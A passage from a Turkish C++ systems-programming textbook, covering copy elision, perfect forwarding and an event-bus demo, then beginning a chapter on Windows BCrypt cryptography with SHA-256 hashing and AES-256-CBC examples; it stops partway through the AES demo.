        std::cout << "    Destructor (" << id_ << ")" << std::endl;
    }
};

// ── RVO (Return Value Optimization) ──
// Fonksiyon içinde oluşturulan geçici nesne doğrudan çağıran tarafta inşa edilir
Widget CreateRVO() {
    return Widget(1); // Geçici rvalue → RVO (C++17'de GARANTİ)
}

// ── NRVO (Named RVO) ──
// İsimli nesne de optimize edilebilir (ama GARANTİ DEĞİL)
Widget CreateNRVO() {
    Widget w(2);     // İsimli nesne
    return w;        // NRVO — derleyici genellikle optimize eder
}

// ── NRVO bozulur: birden fazla dönüş yolu ──
Widget CreateConditional(bool flag) {
    Widget a(3);
    Widget b(4);
    if (flag) return a; // Hangisinin döneceği belirsiz → NRVO yapılamaz
    return b;           // Move constructor çağrılır
}

int main() {
    std::cout << "=== Copy Elision Demo ===" << std::endl;
    
    std::cout << "\n-- RVO (garanti, C++17) --" << std::endl;
    Widget w1 = CreateRVO();
    // Beklenen: sadece 1 Constructor çağrısı (kopya/move YOK)
    
    std::cout << "\n-- NRVO (genellikle olur) --" << std::endl;
    Widget w2 = CreateNRVO();
    // Beklenen: muhtemelen sadece 1 Constructor (NRVO)
    
    std::cout << "\n-- Kosullu donus (NRVO bozulur) --" << std::endl;
    Widget w3 = CreateConditional(true);
    // Beklenen: Constructor + Move Constructor (NRVO yapılamaz)
    
    std::cout << "\n-- Scope sonu --" << std::endl;
    return 0;
}
```

---

## 21.6 — Perfect Forwarding ve Universal References

### 🔬 Problem

Bir wrapper fonksiyon yazıyorsun. Argümanı başka bir fonksiyona iletmek istiyorsun. Ama argüman lvalue mı rvalue mı? `const` mu değil mi? Bu bilgiyi **kaybetmeden** iletmek gerekir. Bu perfect forwarding'dir.

### 📌 Mini Örnek: std::forward Neden Gerekli

```cpp
// mini_perfect_forward.cpp
// Derleme: cl /EHsc /W4 /std:c++17 mini_perfect_forward.cpp

#include <iostream>
#include <string>
#include <utility>
#include <memory>

// Hedef fonksiyon: argümanın value category'sini raporlar
void Target(int& x)        { std::cout << "    Target(int& lvalue)" << std::endl; }
void Target(int&& x)       { std::cout << "    Target(int&& rvalue)" << std::endl; }
void Target(const int& x)  { std::cout << "    Target(const int& const lvalue)" << std::endl; }

// ══════════════════════════════════════
// YANLIŞ: Argümanı her zaman lvalue olarak iletir
// ══════════════════════════════════════
template<typename T>
void BadWrapper(T&& arg) {
    // arg bir İSİM → her zaman lvalue!
    // Rvalue geçilse bile lvalue olarak iletilir → YANLIŞ!
    Target(arg);
}

// ══════════════════════════════════════
// DOĞRU: std::forward ile perfect forwarding
// ══════════════════════════════════════
template<typename T>
void GoodWrapper(T&& arg) {
    // std::forward: T'ye göre karar verir
    // T = int&  → forward lvalue döndürür
    // T = int   → forward rvalue döndürür
    Target(std::forward<T>(arg));
}

// ══════════════════════════════════════
// Pratik: make_unique'in basitleştirilmişi
// ══════════════════════════════════════
template<typename T, typename... Args>
std::unique_ptr<T> MakeUnique(Args&&... args) {
    // Her argümanı orijinal value category'siyle T'nin constructor'ına ilet
    return std::unique_ptr<T>(new T(std::forward<Args>(args)...));
}

struct Player {
    std::string name;
    int level;
    
    Player(std::string n, int l) : name(std::move(n)), level(l) {
        std::cout << "    Player(" << name << ", " << level << ") constructed" << std::endl;
    }
};

int main() {
    std::cout << "=== Perfect Forwarding ===" << std::endl;
    
    int x = 42;
    
    std::cout << "\n-- Bad Wrapper (hep lvalue iletir) --" << std::endl;
    std::cout << "  x (lvalue):       "; BadWrapper(x);
    std::cout << "  42 (rvalue):      "; BadWrapper(42);    // YANLIŞ: lvalue olarak iletir!
    std::cout << "  move(x) (rvalue): "; BadWrapper(std::move(x)); // YANLIŞ!
    
    std::cout << "\n-- Good Wrapper (perfect forward) --" << std::endl;
    std::cout << "  x (lvalue):       "; GoodWrapper(x);
    std::cout << "  42 (rvalue):      "; GoodWrapper(42);    // DOĞRU: rvalue olarak iletir
    std::cout << "  move(x) (rvalue): "; GoodWrapper(std::move(x)); // DOĞRU!
    
    std::cout << "\n-- MakeUnique (variadic forward) --" << std::endl;
    auto p1 = MakeUnique<Player>("Berkehan", 42);    // string rvalue → move
    std::string name = "Ahmet";
    auto p2 = MakeUnique<Player>(name, 10);            // string lvalue → copy
    auto p3 = MakeUnique<Player>(std::move(name), 99); // string rvalue → move
    
    std::cout << "  name after move: '" << name << "' (bos)" << std::endl;
    
    return 0;
}
```

---

## 21.7 — Reference Collapsing Kuralları

```
T&  &   → T&    (lvalue ref + lvalue ref = lvalue ref)
T&  &&  → T&    (lvalue ref + rvalue ref = lvalue ref)  
T&& &   → T&    (rvalue ref + lvalue ref = lvalue ref)
T&& &&  → T&&   (rvalue ref + rvalue ref = rvalue ref)

KURAL: lvalue reference varsa, sonuç HER ZAMAN lvalue reference olur.
       Tek istisna: her ikisi de rvalue reference → rvalue reference.

Bu kurallar, universal reference (T&&) mekanizmasının temelidir.
```

---

## 21.8 — 🏭 Büyük Proje: High-Performance Event System

Move semantics, perfect forwarding, CRTP ve variadic templates'i birleştiren gerçek bir event/callback sistemi:

```cpp
// event_system.cpp
// Derleme: cl /EHsc /W4 /std:c++17 event_system.cpp
//
// Kullanılan teknikler:
//   - Move semantics (callback taşıma)         (21.2)
//   - Rule of Five / Zero                        (21.3)
//   - std::move doğru kullanım                   (21.4)
//   - Perfect forwarding (emit argümanları)      (21.6)
//   - Variadic templates (farklı imzalı eventler)(20.6)

#include <iostream>
#include <functional>
#include <vector>
#include <string>
#include <unordered_map>
#include <any>
#include <chrono>

// ══════════════════════════════════════
// Type-safe Event Bus
// ══════════════════════════════════════

// Her event tipi için ayrı listener listesi tutan event bus.
// Callback'ler std::function ile tutulur — move ile eklenir.

class EventBus {
    // Event tipi → callback listesi
    // std::any ile type-erased → farklı imzalı callback'ler aynı map'te
    std::unordered_map<std::string, std::vector<std::any>> listeners_;
    int totalEmits_ = 0;

public:
    // ── Listener ekle: callback'i MOVE ederek al ──
    template<typename... Args>
    void On(const std::string& event, std::function<void(Args...)> callback) {
        // callback'i move ediyoruz — kopyalama yok!
        listeners_[event].push_back(std::move(callback));
    }
    
    // Lambda için kolaylık overload'u (perfect forwarding)
    template<typename F>
    void On(const std::string& event, F&& callback) {
        using FuncType = std::function<decltype(callback)>;
        // Forward ile lambda'yı orijinal haliyle aktar
        listeners_[event].push_back(std::forward<F>(callback));
    }
    
    // ── Event yayınla: argümanları perfect forward et ──
    template<typename... Args>
    void Emit(const std::string& event, Args&&... args) {
        auto it = listeners_.find(event);
        if (it == listeners_.end()) return;
        
        totalEmits_++;
        
        using CallbackType = std::function<void(std::decay_t<Args>...)>;
        
        for (auto& listener : it->second) {
            try {
                auto& cb = std::any_cast<CallbackType&>(listener);
                // Perfect forward: argümanlarıörijinal value category ile ilet
                cb(std::forward<Args>(args)...);
            } catch (const std::bad_any_cast&) {
                // Tip uyuşmazlığı — bu listener bu imzayla eşleşmiyor
            }
        }
    }
    
    size_t ListenerCount(const std::string& event) const {
        auto it = listeners_.find(event);
        return (it != listeners_.end()) ? it->second.size() : 0;
    }
    
    int TotalEmits() const { return totalEmits_; }
};

// ══════════════════════════════════════
// Event veri yapıları (move-optimized)
// ══════════════════════════════════════

struct PlayerJoinEvent {
    std::string playerName;  // move'lanabilir → taşıma ucuz
    int level;
    
    PlayerJoinEvent(std::string name, int lvl)
        : playerName(std::move(name)), level(lvl) {} // string'i MOVE et
};

struct ChatMessage {
    std::string sender;
    std::string content;
    
    ChatMessage(std::string s, std::string c)
        : sender(std::move(s)), content(std::move(c)) {}
};

int main() {
    std::cout << "=== High-Performance Event System ===" << std::endl;
    
    EventBus bus;
    
    // ── Listener'ları kaydet ──
    // Lambda'lar move-capture ile verimli çalışır
    
    bus.On("player_join", std::function<void(std::string, int)>(
        [](std::string name, int level) {
            std::cout << "  [LOG] Oyuncu katildi: " << name 
                      << " (seviye " << level << ")" << std::endl;
        }
    ));
    
    bus.On("player_join", std::function<void(std::string, int)>(
        [](std::string name, int level) {
            std::cout << "  [UI] Hos geldin mesaji gosterildi: " << name << std::endl;
        }
    ));
    
    bus.On("chat", std::function<void(std::string, std::string)>(
        [](std::string sender, std::string msg) {
            std::cout << "  [CHAT] " << sender << ": " << msg << std::endl;
        }
    ));
    
    bus.On("damage", std::function<void(int, int, float)>(
        [](int attackerId, int targetId, float amount) {
            std::cout << "  [COMBAT] " << attackerId << " → " << targetId 
                      << " (" << amount << " hasar)" << std::endl;
        }
    ));
    
    // ── Event'leri yayınla ──
    std::cout << "\n-- Event Yayinlama --" << std::endl;
    
    // String rvalue → move ile iletilir (kopya yok)
    bus.Emit("player_join", std::string("Berkehan"), 42);
    bus.Emit("player_join", std::string("Ahmet"), 15);
    
    bus.Emit("chat", std::string("Berkehan"), std::string("Merhaba dunya!"));
    
    bus.Emit("damage", 1, 2, 45.5f);
    bus.Emit("damage", 2, 1, 30.0f);
    
    // ── Performans testi ──
    std::cout << "\n-- Performans Testi (100K emit) --" << std::endl;
    
    bus.On("perf_test", std::function<void(int)>([](int x) { 
        volatile int sink = x; // Optimize edilmesin
        (void)sink;
    }));
    
    auto start = std::chrono::steady_clock::now();
    for (int i = 0; i < 100'000; i++) {
        bus.Emit("perf_test", i);
    }
    auto us = std::chrono::duration_cast<std::chrono::microseconds>(
        std::chrono::steady_clock::now() - start).count();
    
    std::cout << "  100K emit: " << us << " us ("
              << (100'000'000LL / std::max(1LL, us)) << " emit/sec)" << std::endl;
    
    std::cout << "\n-- Istatistikler --" << std::endl;
    std::cout << "  player_join listener: " << bus.ListenerCount("player_join") << std::endl;
    std::cout << "  chat listener:        " << bus.ListenerCount("chat") << std::endl;
    std::cout << "  Toplam emit:          " << bus.TotalEmits() << std::endl;
    
    return 0;
}
```

---

## 21.9 — Bölüm Özeti

| Konu | Mini Örnek | Ne Gösteriyor |
|------|-----------|---------------|
| Value Categories | `mini_value_categories.cpp` | lvalue/rvalue/xvalue tespiti, `T&&` tip çıkarımı |
| Move Semantics | `mini_move_basics.cpp` | 10MB buffer: kopya vs move **benchmark** (100x+ fark) |
| Rule of Five/Zero | `mini_rule_of_five.cpp` | Raw kaynak → 5 fonksiyon vs RAII → 0 fonksiyon karşılaştırma |
| std::move gerçeği | `mini_move_truth.cpp` | move sadece cast, const'a move yapılamaz, moved-from durum |
| Copy Elision / RVO | `mini_copy_elision.cpp` | RVO (garantili), NRVO, koşullu dönüşte NRVO bozulması |
| Perfect Forwarding | `mini_perfect_forward.cpp` | Bad vs Good wrapper, MakeUnique implementasyonu |
| **Event System** | `event_system.cpp` | **Tüm konuları birleştiren** high-perf callback sistemi |

---

## 📝 Bölüm Sonu Ödevi

### Ödev 1: "String Builder" (Orta)

Move optimized string builder:
- `StringBuilder::Append(args...)` variadic, her argümanı string'e çevirip eklesin
- İç buffer `std::string` — `reserve` + `move` ile gereksiz kopyadan kaçın
- `Build()` fonksiyonu son string'i **move** ile döndürsün (RVO)
- Benchmark: naive `s += a + b + c` vs `StringBuilder` karşılaştır

### Ödev 2: "Object Pool with Move" (İleri)

Move-aware nesne havuzu:
- `Pool<T>::Acquire()` → `unique_ptr<T, Deleter>` döndürsün (custom deleter ile geri dönüş)
- Nesne serbest bırakıldığında havuza geri eklensin (yok edilmesin)
- Move-only semantics (kopyalama yasak)
- Bölüm 19'daki arena allocator ile entegre et

### Ödev 3: "Async Pipeline" (İleri — Kısım III Projesi)

Perfect forwarding ile async iş pipeline'ı:
- `Pipeline::Then(func)` ile zincirleme fonksiyon ekle
- Her fonksiyon öncekinin çıktısını alır, kendi çıktısını üretir
- Argümanlar perfect forward ile iletilsin — gereksiz kopya sıfır
- `Pipeline::Execute()` tüm zinciri çalıştırsın, `std::future` döndürsün

---

*Sonraki Bölüm: **Bölüm 22 — Kriptografi Temelleri: AES, RSA, Hashing, HMAC ve Windows CryptoAPI/BCrypt ile Güvenli İletişim***


# BÖLÜM 22: Kriptografi Temelleri — AES, RSA, Hashing, HMAC ve Windows BCrypt/CNG

**Yazar:** Berkehan Arda ÖZDEMİR (2250356014)

---

> *"Kriptografi, bilgi güvenliğinin matematiksel temelidir. Şifreleme olmadan gizlilik, hashing olmadan bütünlük, dijital imza olmadan kimlik doğrulama mümkün değildir. Bu üç ayak, modern siber güvenliğin ta kendisidir."*

---

## 22.0 — Bu Bölümde Ne Öğreneceksin?

- Simetrik şifreleme (AES-CBC, AES-GCM) ve asimetrik şifreleme (RSA) arasındaki farkı
- **Hashing** (SHA-256, SHA-512) ile veri bütünlüğü doğrulamayı
- **HMAC** ile mesaj kimlik doğrulamasını
- **Key Derivation Functions** (PBKDF2, bcrypt) ile parola güvenliğini
- Windows **BCrypt/CNG** API'si ile production-grade kriptografi uygulamayı
- **Dijital imza** mekanizmasını (RSA-SHA256) ve sertifika doğrulamayı
- Her kavramdan sonra çalışan mini örnek + bölüm sonunda birleştirici proje

---

## 22.1 — Kriptografi Neden Önemli?

### 🏘️ Köylü Mantığı

Bir mektup gönderiyorsun. Üç sorun var:
1. **Gizlilik:** Postacı mektubu okuyabilir mi? → **Şifreleme** (AES, RSA)
2. **Bütünlük:** Mektup yolda değiştirildi mi? → **Hashing** (SHA-256)
3. **Kimlik:** Mektubu gerçekten sen mi yazdın? → **Dijital İmza** (RSA-SHA256)

### 🔬 Kriptografi Kategorileri

```
Kriptografi
├── Simetrik Şifreleme (tek anahtar)
│   ├── Block Cipher: AES-128/256 (CBC, GCM, CTR modları)
│   └── Stream Cipher: ChaCha20
│
├── Asimetrik Şifreleme (public/private anahtar çifti)
│   ├── RSA (şifreleme + imza)
│   ├── ECDSA (sadece imza, daha hızlı)
│   └── Diffie-Hellman (anahtar değişimi)
│
├── Hash Fonksiyonları (tek yönlü)
│   ├── SHA-256, SHA-512 (güvenli)
│   ├── SHA-3 / Keccak (yeni nesil)
│   └── MD5, SHA-1 (KIRILMIŞ — kullanma!)
│
├── MAC (Mesaj Doğrulama Kodu)
│   ├── HMAC-SHA256
│   └── Poly1305
│
└── Key Derivation (Parola → Anahtar)
    ├── PBKDF2
    ├── bcrypt / scrypt
    └── Argon2 (modern önerilen)
```

**Windows CNG (Cryptography Next Generation)** API'si tüm bu algoritmaları native olarak sağlar. OpenSSL gibi üçüncü parti kütüphane gerekmez.

---

## 22.2 — Windows BCrypt API Temelleri

### 🔬 API Mimarisi

```
User-mode Uygulama
│
├→ bcrypt.dll (BCrypt* fonksiyonları)     ← Algoritma implementasyonları
│   └→ BCryptOpenAlgorithmProvider()      ← Algoritma seç
│   └→ BCryptGenerateSymmetricKey()       ← Anahtar oluştur
│   └→ BCryptEncrypt() / BCryptDecrypt()  ← Şifrele / Çöz
│   └→ BCryptCreateHash() / BCryptHashData() ← Hash hesapla
│
├→ ncrypt.dll (NCrypt* fonksiyonları)     ← Anahtar depolama (TPM, smart card)
│
└→ crypt32.dll                            ← Sertifika işlemleri
```

**Temel akış** (her BCrypt işlemi için):
```
1. BCryptOpenAlgorithmProvider()  → Algoritma handle'ı al
2. [İşlem yap]                    → Encrypt, Hash, Sign...
3. BCryptCloseAlgorithmProvider() → Handle'ı kapat
```

---

## 22.3 — 🏭 Proje: SHA-256 Hasher — Dosya ve String Hashing

Hash fonksiyonları, kriptografinin temel yapı taşıdır. Herhangi bir boyuttaki veriyi sabit uzunlukta (256 bit) bir "parmak izine" dönüştürür.

```cpp
// sha256_hasher.cpp
// Derleme: cl /EHsc /W4 /std:c++17 sha256_hasher.cpp bcrypt.lib
//
// SHA-256 ile string ve dosya hash'leme.
// Kullanım alanları:
//   - Dosya bütünlük doğrulama (forensic)
//   - Parola hash'leme (YANLIŞ: düz SHA kullanılmaz, PBKDF2 kullan)
//   - Dijital imza altyapısı
//   - Malware imza veritabanı

#include <Windows.h>
#include <bcrypt.h>
#include <iostream>
#include <fstream>
#include <vector>
#include <string>
#include <sstream>
#include <iomanip>

#pragma comment(lib, "bcrypt.lib")

// NTSTATUS kontrol makrosu
#define NT_SUCCESS(Status) (((NTSTATUS)(Status)) >= 0)

// ══════════════════════════════════════
// RAII Wrapper: BCrypt Algorithm Handle
// ══════════════════════════════════════
class BcryptAlgorithm {
    BCRYPT_ALG_HANDLE handle_ = nullptr;
public:
    BcryptAlgorithm(LPCWSTR algId, ULONG flags = 0) {
        NTSTATUS status = BCryptOpenAlgorithmProvider(
            &handle_, algId, nullptr, flags
        );
        if (!NT_SUCCESS(status)) {
            throw std::runtime_error("BCryptOpenAlgorithmProvider failed: " +
                                      std::to_string(status));
        }
    }
    ~BcryptAlgorithm() {
        if (handle_) BCryptCloseAlgorithmProvider(handle_, 0);
    }
    BcryptAlgorithm(const BcryptAlgorithm&) = delete;
    BcryptAlgorithm& operator=(const BcryptAlgorithm&) = delete;
    BCRYPT_ALG_HANDLE Get() const { return handle_; }
};

// ══════════════════════════════════════
// RAII Wrapper: BCrypt Hash Handle
// ══════════════════════════════════════
class BcryptHash {
    BCRYPT_HASH_HANDLE handle_ = nullptr;
    std::vector<UCHAR> hashObject_;
    DWORD hashLength_ = 0;
public:
    BcryptHash(BCRYPT_ALG_HANDLE alg) {
        // Hash nesne boyutunu öğren
        DWORD objectSize = 0, resultLen = 0;
        BCryptGetProperty(alg, BCRYPT_OBJECT_LENGTH,
                          reinterpret_cast<PUCHAR>(&objectSize),
                          sizeof(objectSize), &resultLen, 0);
        
        BCryptGetProperty(alg, BCRYPT_HASH_LENGTH,
                          reinterpret_cast<PUCHAR>(&hashLength_),
                          sizeof(hashLength_), &resultLen, 0);
        
        hashObject_.resize(objectSize);
        
        NTSTATUS status = BCryptCreateHash(
            alg, &handle_,
            hashObject_.data(), objectSize,
            nullptr, 0,  // HMAC anahtarı (nullptr = düz hash)
            0             // Bayraklar
        );
        if (!NT_SUCCESS(status)) {
            throw std::runtime_error("BCryptCreateHash failed");
        }
    }
    
    ~BcryptHash() {
        if (handle_) BCryptDestroyHash(handle_);
    }
    
    BcryptHash(const BcryptHash&) = delete;
    BcryptHash& operator=(const BcryptHash&) = delete;
    
    // Veri ekle (birden fazla kez çağrılabilir — streaming)
    void Update(const void* data, size_t length) {
        NTSTATUS status = BCryptHashData(
            handle_,
            const_cast<PUCHAR>(static_cast<const UCHAR*>(data)),
            static_cast<ULONG>(length), 0
        );
        if (!NT_SUCCESS(status)) {
            throw std::runtime_error("BCryptHashData failed");
        }
    }
    
    // Hash'i sonlandır ve sonucu al
    std::vector<UCHAR> Finish() {
        std::vector<UCHAR> hash(hashLength_);
        NTSTATUS status = BCryptFinishHash(
            handle_, hash.data(), hashLength_, 0
        );
        if (!NT_SUCCESS(status)) {
            throw std::runtime_error("BCryptFinishHash failed");
        }
        return hash;
    }
    
    DWORD HashLength() const { return hashLength_; }
};

// ── Hash'i hex string'e çevir ──
std::string ToHexString(const std::vector<UCHAR>& data) {
    std::ostringstream hex;
    for (auto byte : data) {
        hex << std::setfill('0') << std::setw(2) << std::hex
            << static_cast<int>(byte);
    }
    return hex.str();
}

// ── String hash'le ──
std::string HashString(const std::string& input, LPCWSTR algorithm) {
    BcryptAlgorithm alg(algorithm);
    BcryptHash hash(alg.Get());
    hash.Update(input.data(), input.size());
    return ToHexString(hash.Finish());
}

// ── Dosya hash'le (streaming — büyük dosyalar için) ──
std::string HashFile(const std::string& filePath, LPCWSTR algorithm) {
    BcryptAlgorithm alg(algorithm);
    BcryptHash hash(alg.Get());
    
    std::ifstream file(filePath, std::ios::binary);
    if (!file) throw std::runtime_error("Dosya acilamadi: " + filePath);
    
    char buffer[65536]; // 64 KB bloklar — bellek dostu
    while (file.read(buffer, sizeof(buffer)) || file.gcount() > 0) {
        hash.Update(buffer, static_cast<size_t>(file.gcount()));
    }
    
    return ToHexString(hash.Finish());
}

int main(int argc, char* argv[]) {
    std::cout << "=== SHA-256 Hasher ===" << std::endl;
    
    try {
        // ── String hash örnekleri ──
        std::cout << "\n-- String Hash'leri --" << std::endl;
        
        std::string test1 = "Merhaba Dunya";
        std::string test2 = "Merhaba Dunya!"; // Tek karakter farkı
        std::string test3 = "";                // Boş string
        
        std::cout << "  SHA-256(\"" << test1 << "\"):" << std::endl;
        std::cout << "    " << HashString(test1, BCRYPT_SHA256_ALGORITHM) << std::endl;
        
        std::cout << "  SHA-256(\"" << test2 << "\"):" << std::endl;
        std::cout << "    " << HashString(test2, BCRYPT_SHA256_ALGORITHM) << std::endl;
        
        std::cout << "  SHA-256(\"\"):" << std::endl;
        std::cout << "    " << HashString(test3, BCRYPT_SHA256_ALGORITHM) << std::endl;
        
        // Aynı girdi → aynı hash (deterministik)
        std::cout << "\n  Ayni girdi kontrolu: "
                  << (HashString(test1, BCRYPT_SHA256_ALGORITHM) ==
                      HashString(test1, BCRYPT_SHA256_ALGORITHM) ? "ESIT ✓" : "FARKLI ✗")
                  << std::endl;
        
        // ── Farklı algoritmalar ──
        std::cout << "\n-- Algoritma Karsilastirma --" << std::endl;
        std::string sample = "Windows Internals Mastery";
        
        std::cout << "  MD5    : " << HashString(sample, BCRYPT_MD5_ALGORITHM) << std::endl;
        std::cout << "  SHA-1  : " << HashString(sample, BCRYPT_SHA1_ALGORITHM) << std::endl;
        std::cout << "  SHA-256: " << HashString(sample, BCRYPT_SHA256_ALGORITHM) << std::endl;
        std::cout << "  SHA-512: " << HashString(sample, BCRYPT_SHA512_ALGORITHM) << std::endl;
        
        std::cout << "\n  [!] MD5 ve SHA-1 KIRILMISTIR — guvenlik icin kullanmayin!" << std::endl;
        std::cout << "  [+] SHA-256 veya SHA-512 kullanin." << std::endl;
        
        // ── Dosya hash'leme ──
        if (argc > 1) {
            std::cout << "\n-- Dosya Hash --" << std::endl;
            std::string filePath = argv[1];
            std::cout << "  Dosya: " << filePath << std::endl;
            std::cout << "  SHA-256: " << HashFile(filePath, BCRYPT_SHA256_ALGORITHM)
                      << std::endl;
        }
        
        // ── Avalanche etkisi: 1 bit değişiklik → %50 hash değişimi ──
        std::cout << "\n-- Avalanche Etkisi --" << std::endl;
        std::string a = "test";
        std::string b = "tess"; // Son karakter farklı
        auto ha = HashString(a, BCRYPT_SHA256_ALGORITHM);
        auto hb = HashString(b, BCRYPT_SHA256_ALGORITHM);
        
        // Kaç karakter farklı?
        int diffCount = 0;
        for (size_t i = 0; i < ha.size(); i++) {
            if (ha[i] != hb[i]) diffCount++;
        }
        
        std::cout << "  \"" << a << "\" → " << ha.substr(0, 32) << "..." << std::endl;
        std::cout << "  \"" << b << "\" → " << hb.substr(0, 32) << "..." << std::endl;
        std::cout << "  Farkli hex karakter: " << diffCount << "/" << ha.size()
                  << " (" << (diffCount * 100 / ha.size()) << "%)" << std::endl;
        
    } catch (const std::exception& e) {
        std::cerr << "[-] Hata: " << e.what() << std::endl;
        return 1;
    }
    
    return 0;
}
```

---

## 22.4 — 🏭 Proje: AES-256 Şifreleme/Çözme (CBC ve GCM Modları)

AES (Advanced Encryption Standard), simetrik şifrelemenin altın standardıdır. Aynı anahtar hem şifreleme hem çözme için kullanılır.

```cpp
// aes_crypto.cpp
// Derleme: cl /EHsc /W4 /std:c++17 aes_crypto.cpp bcrypt.lib
//
// AES-256-CBC ve AES-256-GCM ile şifreleme/çözme.
// CBC: klasik mod, IV gerektirir, padding gerektirir
// GCM: modern mod, hem şifreleme hem bütünlük (AEAD)

#include <Windows.h>
#include <bcrypt.h>
#include <iostream>
#include <vector>
#include <string>
#include <random>
#include <iomanip>
#include <cstring>

#pragma comment(lib, "bcrypt.lib")
#define NT_SUCCESS(Status) (((NTSTATUS)(Status)) >= 0)

// ── Rastgele byte dizisi üret (kriptografik güvenli) ──
std::vector<UCHAR> GenerateRandom(size_t length) {
    std::vector<UCHAR> buffer(length);
    // BCryptGenRandom: OS entropy pool'undan kriptografik güvenli
    // rastgele sayı üretir. rand() veya mt19937 KULLANMAYIN!
    NTSTATUS status = BCryptGenRandom(
        nullptr, buffer.data(), static_cast<ULONG>(length),
        BCRYPT_USE_SYSTEM_PREFERRED_RNG
    );
    if (!NT_SUCCESS(status)) {
        throw std::runtime_error("BCryptGenRandom failed");
    }
    return buffer;
}

// ── Hex yazdırma ──
void PrintHex(const std::string& label, const std::vector<UCHAR>& data,
              size_t maxBytes = 32) {
    std::cout << "  " << label << " (" << data.size() << " byte): ";
    for (size_t i = 0; i < std::min(data.size(), maxBytes); i++) {
        std::cout << std::setfill('0') << std::setw(2) << std::hex
                  << static_cast<int>(data[i]);
    }
    if (data.size() > maxBytes) std::cout << "...";
    std::cout << std::dec << std::endl;
}

// ═══════════════════════════════════════
// AES-256-CBC Şifreleme
// ═══════════════════════════════════════
// CBC (Cipher Block Chaining):
//   - Her blok, önceki şifreli blok ile XOR'lanır
//   - IV (Initialization Vector) ilk blok için kullanılır
//   - Padding gerekir (PKCS#7)
//   - Bütünlük kontrolü YOK → ayrıca HMAC gerekir

struct AesCbcResult {
    std::vector<UCHAR> ciphertext;
    std::vector<UCHAR> iv;    // 16 byte
};

AesCbcResult AesCbcEncrypt(const std::vector<UCHAR>& plaintext,
                            const std::vector<UCHAR>& key) {
    // 1. Algoritma aç
    BCRYPT_ALG_HANDLE hAlg = nullptr;
    BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_AES_ALGORITHM, nullptr, 0);
    
    // CBC modunu ayarla
    BCryptSetProperty(hAlg, BCRYPT_CHAINING_MODE,
                      (PUCHAR)BCRYPT_CHAIN_MODE_CBC,
                      sizeof(BCRYPT_CHAIN_MODE_CBC), 0);
    
    // 2. Anahtar oluştur
    BCRYPT_KEY_HANDLE hKey = nullptr;
    // key.data() sabit olduğu için kopya oluşturuyoruz
    std::vector<UCHAR> keyCopy = key;
    BCryptGenerateSymmetricKey(hAlg, &hKey, nullptr, 0,
                               keyCopy.data(), static_cast<ULONG>(keyCopy.size()), 0);
    
    // 3. IV üret (16 byte = AES blok boyutu)
    auto iv = GenerateRandom(16);
    std::vector<UCHAR> ivCopy = iv; // BCryptEncrypt IV'yi değiştirir
    
    // 4. Çıkış boyutunu hesapla (padding dahil)
    DWORD cipherLen = 0;
    BCryptEncrypt(hKey, const_cast<PUCHAR>(plaintext.data()),
                  static_cast<ULONG>(plaintext.size()),
                  nullptr, ivCopy.data(), 16,
                  nullptr, 0, &cipherLen,
                  BCRYPT_BLOCK_PADDING);
    
    // 5. Şifrele
    std::vector<UCHAR> ciphertext(cipherLen);
    ivCopy = iv; // IV'yi tekrar sıfırla
    
    BCryptEncrypt(hKey, const_cast<PUCHAR>(plaintext.data()),
                  static_cast<ULONG>(plaintext.size()),
                  nullptr, ivCopy.data(), 16,
                  ciphertext.data(), cipherLen, &cipherLen,
                  BCRYPT_BLOCK_PADDING);
    
    ciphertext.resize(cipherLen);
    
    BCryptDestroyKey(hKey);
    BCryptCloseAlgorithmProvider(hAlg, 0);
    
    return {ciphertext, iv};
}

std::vector<UCHAR> AesCbcDecrypt(const std::vector<UCHAR>& ciphertext,
                                   const std::vector<UCHAR>& key,
                                   const std::vector<UCHAR>& iv) {
    BCRYPT_ALG_HANDLE hAlg = nullptr;
    BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_AES_ALGORITHM, nullptr, 0);
    BCryptSetProperty(hAlg, BCRYPT_CHAINING_MODE,
                      (PUCHAR)BCRYPT_CHAIN_MODE_CBC,
                      sizeof(BCRYPT_CHAIN_MODE_CBC), 0);
    
    BCRYPT_KEY_HANDLE hKey = nullptr;
    std::vector<UCHAR> keyCopy = key;
    BCryptGenerateSymmetricKey(hAlg, &hKey, nullptr, 0,
                               keyCopy.data(), static_cast<ULONG>(keyCopy.size()), 0);
    
    std::vector<UCHAR> ivCopy = iv;
    DWORD plainLen = 0;
    BCryptDecrypt(hKey, const_cast<PUCHAR>(ciphertext.data()),
                  static_cast<ULONG>(ciphertext.size()),
                  nullptr, ivCopy.data(), 16,
                  nullptr, 0, &plainLen,
                  BCRYPT_BLOCK_PADDING);
    
    std::vector<UCHAR> plaintext(plainLen);
    ivCopy = iv;
    BCryptDecrypt(hKey, const_cast<PUCHAR>(ciphertext.data()),
                  static_cast<ULONG>(ciphertext.size()),
                  nullptr, ivCopy.data(), 16,
                  plaintext.data(), plainLen, &plainLen,
                  BCRYPT_BLOCK_PADDING);
    
    plaintext.resize(plainLen);
    
    BCryptDestroyKey(hKey);
    BCryptCloseAlgorithmProvider(hAlg, 0);
    
    return plaintext;
}

int main() {
    std::cout << "=== AES-256 Kriptografi ===" << std::endl;
    
    try {
        // ── Anahtar üret (256 bit = 32 byte) ──
        auto key = GenerateRandom(32);
        PrintHex("AES-256 Anahtar", key);
        
        // ── Düz metin ──
        std::string message = "Bu gizli bir mesajdir. "
                               "AES-256-CBC ile sifrelenmistir. "
                               "Anahtar olmadan okunamaz!";
        std::vector<UCHAR> plaintext(message.begin(), message.end());
        
        std::cout << "\n  Duz metin: \"" << message << "\"" << std::endl;
        std::cout << "  Boyut: " << plaintext.size() << " byte" << std::endl;
        
        // ── Şifrele ──
        std::cout << "\n-- AES-256-CBC Sifreleme --" << std::endl;
        auto result = AesCbcEncrypt(plaintext, key);
        PrintHex("IV", result.iv);
        PrintHex("Sifreli", result.ciphertext);
        
        // ── Çöz ──
        std::cout << "\n-- AES-256-CBC Cozme --" << std::endl;
        auto decrypted = AesCbcDecrypt(result.ciphertext, key, result.iv);
        std::string decryptedStr(decrypted.begin(), decrypted.end());
        std::cout << "  Cozulen: \"" << decryptedStr << "\"" << std::endl;
        
        // Doğrulama
        bool match = (plaintext == decrypted);
        std::cout << "  Dogrulama: " << (match ? "BASARILI ✓" : "BASARISIZ ✗")
                  << std::endl;
        
        // ── Yanlış anahtar ile çözme denemesi ──
        std::cout << "\n-- Yanlis Anahtar Testi --" << std::endl;
        auto wrongKey = GenerateRandom(32);
        try {
            auto wrongDecrypt = AesCbcDecrypt(result.ciphertext, wrongKey, result.iv);
